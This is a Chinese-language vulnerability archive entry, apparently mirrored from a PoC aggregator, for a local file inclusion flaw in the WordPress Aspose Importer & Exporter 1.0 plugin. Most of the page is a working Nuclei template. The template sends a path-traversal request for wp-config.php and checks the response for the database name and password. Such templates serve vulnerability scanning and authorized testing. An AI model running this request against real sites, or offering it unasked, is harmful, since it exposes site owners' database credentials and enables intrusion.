---
title: 'aspose-ie-file-download: WordPress Aspose Importer & Exporter 1.0 - Local File Inclusion'
cve: ''
severity: 高危
type: ''
vendor: wordpress
product: WordPress Aspose Importer & Exporter 1.0
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-ie-file-download.yaml
biupoc_url: https://poc.biu.life/ti/QZTIPqxYUVx5EPHUcKuI0TWGUhDkZtTA_ifM2M9IVssmcmj3JN4R9hLLRsYvrOUSuH_ZPpeBKwqUcV1b7lOKdWR5xh-wFTmpMEw1SvqijpvAPIvyxu8pLPpL85pt5JKgEL4Gp9i9
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-ie-file-download.yaml
- https://patchstack.com/database/wordpress/plugin/aspose-pdf-exporter/vulnerability/wordpress-aspose-pdf-exporter-plugin-1-9-arbitrary-file-download
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-importer-exporter-arbitrary-file-download-2-0
- https://s4e.io/tools/wordpress-aspose-words-exporter-local-file-inclusion
- https://securityhome.eu/os//exploit.php?eid=1595550524551a1c7c534cc2.13193428
- https://www.exploit-db.com/exploits/39558
---

# aspose-ie-file-download: WordPress Aspose Importer & Exporter 1.0 - Local File Inclusion

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QZTIPqxYUVx5EPHUcKuI0TWGUhDkZtTA_ifM2M9IVssmcmj3JN4R9hLLRsYvrOUSuH_ZPpeBKwqUcV1b7lOKdWR5xh-wFTmpMEw1SvqijpvAPIvyxu8pLPpL85pt5JKgEL4Gp9i9) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：WordPress Aspose Importer & Exporter 1.0
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

WordPress Aspose Importer & Exporter version 1.0 is vulnerable to local file inclusion.

## PoC

```yaml
id: aspose-ie-file-download

info:
  name: WordPress Aspose Importer & Exporter 1.0 - Local File Inclusion
  author: 0x_Akoko
  severity: high
  description: WordPress Aspose Importer & Exporter version 1.0 is vulnerable to local file inclusion.
  reference:
    - https://packetstormsecurity.com/files/131162/
    - https://wordpress.org/plugins/aspose-importer-exporter
  classification:
    cwe-id: CWE-23,CWE-73
  metadata:
    max-request: 1
  tags: aspose,packetstorm,wordpress,wp-plugin,lfi,vuln

http:
  - method: GET
    path:
      - '{{BaseURL}}/wp-content/plugins/aspose-importer-exporter/aspose_import_export_download?file=../../../wp-config.php'

    matchers-condition: and
    matchers:
      - type: word
        words:
          - "DB_NAME"
          - "DB_PASSWORD"
        part: body
        condition: and

      - type: status
        status:
          - 200
# digest: 490a00463044022059550147960a5a51c12b1808bf800ba0f407f48c979561f1da7930de3fd0bc8102206f28099a35e4688769ffaf90bee717bbd75c73324c453f6039f1dfb19f48efea:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_aspose-ie-file-download-wordpress-aspose-importer-exporter-1-0-local-file-inclusion.yaml`](../../pocs/2025/2025_aspose-ie-file-download-wordpress-aspose-importer-exporter-1-0-local-file-inclusion.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/wordpress/aspose-ie-file-download.yaml
- https://patchstack.com/database/wordpress/plugin/aspose-pdf-exporter/vulnerability/wordpress-aspose-pdf-exporter-plugin-1-9-arbitrary-file-download
- https://www.invicti.com/web-application-vulnerabilities/wordpress-plugin-aspose-importer-exporter-arbitrary-file-download-2-0
- https://s4e.io/tools/wordpress-aspose-words-exporter-local-file-inclusion
- https://securityhome.eu/os//exploit.php?eid=1595550524551a1c7c534cc2.13193428
- https://www.exploit-db.com/exploits/39558
